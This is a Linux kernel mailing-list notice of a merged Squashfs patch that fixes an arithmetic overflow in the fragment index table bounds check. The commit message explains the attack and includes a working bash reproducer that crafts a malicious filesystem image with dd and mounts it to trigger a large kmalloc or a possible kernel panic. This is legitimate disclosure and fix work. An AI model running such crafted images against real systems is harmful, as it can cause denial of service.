Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=100.103.45.18
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1797313593;
	b=SnK4v1mybA3qW7WAFXnQBE3bwejOg/Le61xNb9Nl8Y6nuWoeGRCZkGI5rYtAQqYAoGIP
	 kYEQNkyY3v2aiJzTyvUuDiVl22mOUR3twQReTiCr1R8gUFk7vvofGjMwu/XzCrKwY2m7f
	 86bJSzLwyxVeNfrv2QHdKf3xU+iEz7sRqYbv/LUhcq0g5WTKIAIIZ1/wJj9VKoEabj6ZS
	 ApHQJIlOW2Cudnyhm69FNRLbzK/yum3nhh74mqYwNdKK5WuipRvDvu0w9ouqywL1fMMvU
	 df30qDSEjUNxK4Pbw9cNeNoCuYS2v+ob2XmgdP+Hh3NfPuwuywCI7xsJtx+E1Wti2bQ==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1797313593;
	h=Received:DKIM-Signature:Date:To:From:In-Reply-To:References:Subject:
	 Message-Id;
	bh=x/LMkRNoVw9hKPyQ7AIVVJ6u1zesOFsxZCMBfLRX+ng=;
	b=UrO02PcHIWkAQv3l/DHUeXtlXKINSwKQ//7xYaWOH9qaw+o6kc7anKEErcGICR3x3FuV
	 jY1vAU+GNQvl+BJOE2XIraMOWWhYsW69DhBRXeF7HxIZvFv4n6MbDiTGdE0VOfQbhRd9I
	 pjK9VTKoYPiWCErAb4UrfjBt3jepydrf8OUL6dYzHUiCQ3yQPmgwE7JsyBo3FmK+Symuo
	 793PHMjykz38aTCsCpRQml+mBVrpNhKEF29aoLqRaALME4mVz147BNBuIOZ489nZjS4DC
	 Rl0ija7oea7aWRiG6YHQscAUxH731UkZRn5y0XvX+MiV03cm4/SK0E3n9bqOFMf1YmQ==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dkim=pass header.d=linux-foundation.org header.i=@linux-foundation.org header.a=rsa-sha256 header.s=korg header.b=QNaMQ+er;
	arc=none smtp.remote-ip=100.103.45.18
Received: from smtp.kernel.org (quasi.space.kernel.org [100.103.45.18])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1))
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 6DE78606A31F
	for <mm-commits@vger.kernel.org>; Tue, 15 Dec 2026 05:46:33 +0000 (UTC)
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (1024-bit key) header.d=linux-foundation.org header.i=@linux-foundation.org header.a=rsa-sha256 header.s=korg header.b=QNaMQ+er
Received: by smtp.kernel.org (Postfix) with ESMTPSA id 388541F00936;
	Tue, 15 Dec 2026 05:46:33 +0000 (UTC)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
	d=linux-foundation.org; s=korg; t=1797313593;
	bh=x/LMkRNoVw9hKPyQ7AIVVJ6u1zesOFsxZCMBfLRX+ng=;
	h=Date:To:From:In-Reply-To:References:Subject;
	b=QNaMQ+erMxnhmBKeLG5voequovYZwjhbOEgQBDgHHHzwk8CdVwjAOq8ev7qqg32L6
	 IUY/UJPv/oolY61/G58BzKkpT4CRtH+kj5KcO92wRujfVQlWj9J1XKvktABYMYKcrB
	 2lXslC3yuroxORR4Jrp/oiFNmAF7uaB/Lmir0elg=
Date: Mon, 14 Dec 2026 21:46:32 -0800
To: mm-commits@vger.kernel.org,phillip@squashfs.org.uk,
	akpm@linux-foundation.org
From: Andrew Morton <akpm@linux-foundation.org>
In-Reply-To: <20261209235049.821595-12-phillip@squashfs.org.uk>
References: <20261209235049.821595-12-phillip@squashfs.org.uk>
Subject: [merged mm-nonmm-stable] squashfs-fix-fragment-index-table-length-too-large-exploit.patch removed from -mm tree
Message-Id: <20261215054633.388541F00936@smtp.kernel.org>
X-Mailing-List: mm-commits@vger.kernel.org
List-Id: <mm-commits.vger.kernel.org>
List-Post: <mailto:mm-commits@vger.kernel.org>
List-Help: <mailto:mm-commits+help@vger.kernel.org>
List-Subscribe: <mailto:mm-commits+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:mm-commits+unsubscribe@vger.kernel.org>
List-Owner: <mailto:mm-commits+owner@vger.kernel.org>
Precedence: list


The quilt patch titled
     Subject: Squashfs: fix fragment index table length too large exploit
has been removed from the -mm tree.  Its filename was
     squashfs-fix-fragment-index-table-length-too-large-exploit.patch

This patch was dropped because it was merged into the mm-nonmm-stable branch
of git://git.kernel.org/pub/scm/linux/kernel/git/akpm/mm

------------------------------------------------------
From: Phillip Lougher <phillip@squashfs.org.uk>
Subject: Squashfs: fix fragment index table length too large exploit
Date: Wed, 09 Dec 2026 23:50:37 +0000

An attacker can manipulate the fragment count and the fragment table
start values in the superblock, and force the code to kmalloc()
a 4 Mbyte memory region, or try to allocate larger values which
will fail with a warning, and which will panic the kernel if panic on
warn is set.

If the allocation succeeds, these invalid values will be caught when the
code tries to read the data from disk, but, this leaves a small time
window where the 4 Mbyte block is allocated before being freed when
the mount of the filesystem fails.

The exploit relies on arithmetic overflow to evade the following sanity
check:

	if (fragment_table_start + length > next_table)

Specifically, the values of fragment_table_start and length can be
chosen so that they overflow an unsigned long long, and so appear less
than next_table.

Typically, the maximum memory that can be allocated with kmalloc() is
4 Mbytes.  So if length is 4 Mbytes, this means fragment_table_start
needs to be 2^64 - 4 Mbytes, to achieve overflow and produce a zero
length.

This value is beyond the end of any block device, because the maximum
block device is 2^63 - 512 in size (LLONG_MAX >> 9 sectors of 512
bytes).

In practice this means such a large value will be caught when the code
immediately after allocation tries to read the data off disk:

 	table = squashfs_read_table(sb, fragment_table_start, length);

However, the code should check for validity before allocating a large
kmalloc() area, because such allocations can cause memory pressure or
cause the kernel to panic.

This commit checks that fragment_table_start is not too large, and
ensures arithmetic overflow does not occur.

Reproducer
=========

The following script if the eploit works, will fail with the mount
error

mount: attempt to access beyond end of device

=================================================================
#!/bin/bash

ARGS="-quiet -no-progress"

finish() {
	popd 2>&1 > /dev/null
	rm -rf $DIR
	exit 1
}

# Create a Squashfs filesystem with a single file.
#
DIR=$(mktemp -d)

pushd $DIR 2>&1 > /dev/null

echo Create the Squashfs filesystem

if ! mksquashfs - img.sqsh -p "/ d 0777 0 0" -p "/file f 0777 0 0 echo hello" $ARGS; then
	echo Failed to create Squashfs filesystem
	finish

fi

# The fragments field (fragment count) in the superblock is at offset
# 16 bytes.
#
# Over-write the fragments count with 268,435,456 little-endian.
# This will make the kernel try to kmalloc() 4 Mbytes to hold the
# fragment index table.
#

# Write 268,435,456 in little-endian format to file
/usr/bin/echo -en "\x00\x00\x00\x10" > file

# Over-write the fragments count in the superblock
echo Over-write the fragments count in the superblock

dd bs=1 seek=16 if=file of=img.sqsh count=4 conv=notrunc status=none

# The fragment table start (start of the index table) in the superblock
# is at offset 80 bytes.
#
# Over-write the value with 2^64 - 4 Mbytes little-endian.
# This value with the index table length will overflow an unsigned
# long long, giving the value 0.  This will evade the sanity check.

# Write 2^64 - 4 Mbytes in little-endian format to file
/usr/bin/echo -en "\x00\x00\xc0\xff\xff\xff\xff\xff" > file

# Over-write the fragment table start in the superblock
echo Over-write the fragment table start in the superblock

dd bs=1 seek=80 if=file of=img.sqsh count=8 conv=notrunc status=none

# Mount the filesystem to /mnt
echo Mount the filesystem to /mnt

# If the eploit works, the mount will fail with
# mount: attempt to access beyond end of device

if ! mount -t squashfs img.sqsh /mnt; then
	echo Mount of Squashfs filesystem failed
	finish
fi

popd 2>&1 > /dev/null

rm -rf $DIR
=================================================================

Link: https://patch.msgid.link/20261209235049.821595-12-phillip@squashfs.org.uk
Signed-off-by: Phillip Lougher <phillip@squashfs.org.uk>
Signed-off-by: Andrew Morton <akpm@linux-foundation.org>

 fs/squashfs/fragment.c |    3 ++-
 1 file changed, 2 insertions(+), 1 deletion(-)

--- a/fs/squashfs/fragment.c~squashfs-fix-fragment-index-table-length-too-large-exploit
+++ a/fs/squashfs/fragment.c
@@ -72,7 +72,8 @@ __le64 *squashfs_read_fragment_index_tab
 	 * this check also traps instances where fragment_table_start is
 	 * incorrectly larger than the next table start
 	 */
-	if (fragment_table_start + length > next_table)
+	if (fragment_table_start >= next_table ||
+				length > (next_table - fragment_table_start))
 		return ERR_PTR(-EINVAL);
 
 	table = squashfs_read_table(sb, fragment_table_start, length);
_

Patches currently in -mm which might be from phillip@squashfs.org.uk are


